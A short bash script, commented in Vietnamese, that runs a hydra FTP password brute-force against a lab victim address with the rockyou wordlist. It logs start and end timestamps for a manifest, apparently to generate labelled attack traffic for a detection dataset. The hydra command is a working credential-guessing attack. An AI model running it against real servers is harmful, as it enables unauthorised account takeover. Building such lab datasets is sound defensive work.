#!/bin/bash
# S1 — FTP brute-force (chay tren ATTACKER trong lab cach ly).
# Ghi timestamp bat dau/ket thuc de dien manifest.
set -e
VICTIM="${1:-192.168.207.199}"
USER="${2:-demo_target}"
WORDLIST="${3:-/usr/share/wordlists/rockyou.txt}"
echo "=== S1 FTP brute-force -> $VICTIM:21 user=$USER ==="
echo "NOTE: tat background_traffic truoc khi chay. Can du 2000 phien FTP cho mot cua so."
echo "START $(date '+%Y-%m-%d %H:%M:%S %z') epoch=$(date +%s)"
# Gioi han thu: -t 4 parallel, -V verbose; dung wordlist ngan neu rockyou qua lon
hydra -l "$USER" -P "$WORDLIST" -t 4 -V -f ftp://"$VICTIM" || true
echo "END   $(date '+%Y-%m-%d %H:%M:%S %z') epoch=$(date +%s)"
